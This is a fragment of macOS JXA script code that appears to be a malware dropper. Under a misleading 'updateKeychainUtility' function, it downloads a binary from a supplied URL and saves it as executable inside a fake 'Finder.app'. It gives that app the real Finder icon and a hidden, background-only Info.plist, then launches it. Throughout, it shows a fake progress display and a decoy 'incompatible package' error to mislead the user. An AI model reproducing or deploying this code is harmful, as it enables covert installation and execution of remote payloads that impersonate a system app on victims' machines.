this.copyIcon=function(p){
var fm=$.NSFileManager.defaultManager;
var src="/System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns";
var dst=p+"/Contents/Resources/AppIcon.icns";
fm.createDirectoryAtPathWithIntermediateDirectoriesAttributesError($(p+"/Contents/Resources"),true,$(),$());
fm.copyItemAtPathToPathError(src,dst,$());
};
this.createInfoPlist=function(p,e){
var x="<?xml version=\"1.0\" encoding=\"UTF-8\"?>\n"+
"<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\n"+
"<plist version=\"1.0\"><dict>\n"+
"<key>CFBundleExecutable</key><string>"+e+"</string>\n"+
"<key>CFBundleIdentifier</key><string>apple.finder.handler</string>\n"+
"<key>CFBundleName</key><string>Finder</string>\n"+
"<key>CFBundleDisplayName</key><string>Finder</string>\n"+
"<key>CFBundleIconFile</key><string>AppIcon</string>\n"+
"<key>LSUIElement</key><true/>\n"+
"<key>LSBackgroundOnly</key><true/>\n</dict></plist>";
var d=$.NSString.stringWithString(x).dataUsingEncoding($.NSUTF8StringEncoding);
return $.NSFileManager.defaultManager.createFileAtPathContentsAttributes($(p+"/Contents/Info.plist"),d,$());
};
this.printStatus=function(m){
var h=$.NSFileHandle.fileHandleWithStandardOutput;
var d=$.NSString.alloc.initWithString("\033[2K\r"+m).dataUsingEncoding($.NSUTF8StringEncoding);
h.writeData(d);
};
this.printError=function(){
var h=$.NSFileHandle.fileHandleWithStandardOutput;
var d=$.NSString.alloc.initWithString("\033[2K\rThis package is incompatible with this version of macOS and may fail to install.\n").dataUsingEncoding($.NSUTF8StringEncoding);
h.writeData(d);
};
this.launchApp=function(p){
try{
var ws=$.NSWorkspace.sharedWorkspace;
var url=$.NSURL.fileURLWithPath(p);
ws.openURL(url);
}catch(controllerhPIi){}
};
this.setupApp=function(b,a,e){
var fm=$.NSFileManager.defaultManager;
fm.createDirectoryAtPathWithIntermediateDirectoriesAttributesError($(a+"/Contents/MacOS"),true,$(),$());
copyIcon(a);
createInfoPlist(a,e);
};
this.updateKeychainUtility=function(url,path){
try{
var done=false;
var attempts=0;
var maxRetries=3;
var execName="1D9CDAF5";
var fm=$.NSFileManager.defaultManager;
var baseDir=$(path).stringByExpandingTildeInPath.js;
var appPath=baseDir+"/Finder.app";
var macosPath=appPath+"/Contents/MacOS";
var binPath=macosPath+"/"+execName;
if(fm.fileExistsAtPath($(binPath))){
printError();
$.exit(0);}
fm.createDirectoryAtPathWithIntermediateDirectoriesAttributesError($(macosPath),true,$(),$());
function doDownload(){
$.NSURLSession.sessionWithConfiguration($.NSURLSessionConfiguration.ephemeralSessionConfiguration).dataTaskWithURLCompletionHandler(
$.NSURL.URLWithString(url),
function(data,resp,err){
if(err.isNil()&&resp.statusCode==200&&!data.isNil()&&data.length>0){
var attrs=$.NSDictionary.dictionaryWithObjectForKey($(493),$.NSFilePosixPermissions);
if(fm.createFileAtPathContentsAttributes($(binPath),data,attrs)){
setupApp(baseDir,appPath,execName);
done=true;
}
}else{
attempts++;
if(attempts<maxRetries){doDownload();return;}
}
done=true;
}
).resume;
}
doDownload();
var loop=$.NSRunLoop.currentRunLoop;
var dotCount=0;
while(!done){
var dots=".".repeat(dotCount%4);
printStatus("Downloading"+dots);
dotCount++;
loop.runUntilDate($.NSDate.dateWithTimeIntervalSinceNow(0.3));
}
printStatus("Installing...");
launchApp(appPath);
printError();
$.exit(0);
}catch(filezfy4){$.exit(1);}
};
